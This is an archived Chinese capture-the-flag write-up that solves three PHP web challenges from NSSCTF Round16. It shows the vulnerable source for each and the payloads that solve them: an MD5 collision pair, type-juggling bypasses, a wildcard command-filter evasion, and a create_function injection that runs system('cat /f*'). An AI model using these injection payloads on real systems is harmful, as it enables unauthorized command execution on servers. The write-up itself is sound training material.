---
title: NSSCTF Round16 Basic
author: AsaL1n
blog_name: A day in AsaL1n
blog_url: https://asal1n.github.io/
source_url: https://asal1n.github.io/2024/01/21/NSSCTF%20Round16%20Basic
published_at: '2024-01-20'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: NSSCTF Round16 Basic 期末考考完回来，ctf开始复健了 1.RCE但是没有完全RCE上来给了源码 123456789101112<?php error_reporting(0); highlight_file(__file__);
  include('level2.php');if (isset($_...
license: 版权归原作者所有
content_hash: sha256:de89c98d1dd38374257f085f8abf36d9f4f2f2f49bef933b2e7f7531666e1db3
---

> **原文标题**：NSSCTF Round16 Basic
> **作者 / 博客**：AsaL1n（[A day in AsaL1n](https://asal1n.github.io/)）
> **原文链接**：<https://asal1n.github.io/2024/01/21/NSSCTF%20Round16%20Basic>
> **发布日期**：2024-01-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> 期末考考完回来，ctf开始复健了

## 1.RCE但是没有完全RCE

上来给了源码

```php
<?php
error_reporting(0);
highlight_file(__file__);
include('level2.php');
if (isset($_GET['md5_1']) && isset($_GET['md5_2'])) {
if ((string)$_GET['md5_1'] !== (string)$_GET['md5_2'] && md5($_GET['md5_1']) === md5($_GET['md5_2'])) {
if (isset($_POST['md5_3'])&&md5($_POST['md5_3']) == md5($_POST['md5_3'])) {
echo $level2;
} else {
echo "您！！！！！那么现在阁下又该如何应对呢";     }
} else {     echo "还在用传统方法？？？？";   }
} else {   echo "来做做熟悉的MD5~"; }
```

一个第一个md5是md5强碰撞

```
md5_1=%4d%c9%68%ff%0e%e3%5c%20%95%72%d4%77%7b%72%15%87%d3%6f%a7%b2%1b%dc%56%b7%4a%3d%c0%78%3e%7b%95%18%af%bf%a2%00%a8%28%4b%f3%6e%8e%4b%55%b3%5f%42%75%93%d8%49%67%6d%a0%d1%55%5d%83%60%fb%5f%07%fe%a2&md5_2=%4d%c9%68%ff%0e%e3%5c%20%95%72%d4%77%7b%72%15%87%d3%6f%a7%b2%1b%dc%56%b7%4a%3d%c0%78%3e%7b%95%18%af%bf%a2%02%a8%28%4b%f3%6e%8e%4b%55%b3%5f%42%75%93%d8%49%67%6d%a0%d1%d5%5d%83%60%fb%5f%07%fe%a2
```

第二个直接传参1就可以

![image-20240121154425016](./images/01.webp)

看到下一个页面

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
$shell = $_POST['shell'];
$cmd = $_GET['cmd'];
if(preg_match('/f|l|a|g|\*|\?/i',$cmd)){
    die("Hacker!!!!!!!!");
}
eval($shell($cmd));
```

![image-20240121160953571](./images/02.webp)

直接通配符就好了

![image-20240121161246917](./images/03.webp)

之前香山杯遇到过类似的，那个时候是这样的

```
cd /;more `php -r "echo chr(102).chr(49).chr(97).chr(103);"`
```

不过这里看了看/bin，没看到php，就用不了了

## 2.了解过PHP特性吗

```php
 <?php
error_reporting(0);
highlight_file(__FILE__);
include("rce.php");
$checker_1 = FALSE;
$checker_2 = FALSE;
$checker_3 = FALSE;
$checker_4 = FALSE;
$num = $_GET['num'];
if (preg_match("/[0-9]/", $num)) {
    die("no!!");
}
if (intval($num)) {
    $checker_1 = TRUE;
}
if (isset($_POST['ctype']) && isset($_POST['is_num'])) {
    $ctype = strrev($_POST['ctype']);
    $is_num = strrev($_POST['is_num']);
    if (ctype_alpha($ctype) && is_numeric($is_num) && md5($ctype) == md5($is_num)) {
        $checker_2 = TRUE;
    }
}
$_114 = $_GET['114'];
$_514 = $_POST['514'];
if (isset($_114) && intval($_114) > 114514 && strlen($_114) <= 3) {
    if (!is_numeric($_514) && $_514 > 9999999) {
        $checker_3 = TRUE;
    }
}
$arr4y = $_POST['arr4y'];
if (is_array($arr4y)) {
    for ($i = 0; $i < count($arr4y); $i++) {
        if ($arr4y[$i] === "NSS") {
            die("no!");
        }
        $arr4y[$i] = intval($arr4y[$i]);
    }
    if (array_search("NSS", $arr4y) === 0) {
        $checker_4 = TRUE;
    }
}
if ($checker_1 && $checker_2 && $checker_3 && $checker_4) {
    echo $rce;
}
```

考点还是蛮多的

### checker_1

判断一个不含有0-9字符的值是数字

这里可以直接num=true，判是否为字符的时候按照1算

### checker_2

```php
if (isset($_POST['ctype']) && isset($_POST['is_num'])) {
    $ctype = strrev($_POST['ctype']);
    $is_num = strrev($_POST['is_num']);
    if (ctype_alpha($ctype) && is_numeric($is_num) && md5($ctype) == md5($is_num)) {
        $checker_2 = TRUE;
    }
```

将两个值全部翻转，要求一个全是字母一个全是数字，然后弱比较

找一个纯数字一个纯字母的字符串，md5的结果是0e开头的就行

ctype=OZDCKNQ&is_num=807016042

### checker_3

这个比较简单，只要使用1e9，比较的时候会作为科学计数法

第二个用999999999a就可以

### checker_4

最后一个使用[空格]NSS即可让他匹配到NSS

![image-20240121194850025](./images/04.webp)

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
$nss=$_POST['nss'];
$shell = $_POST['shell'];
if(isset($shell)&& isset($nss)){
    $nss_shell = create_function($shell,$nss);
}
```

最后是一个create_function的注入

```
shell=&nss=1;}system('cat /f*');/*
```
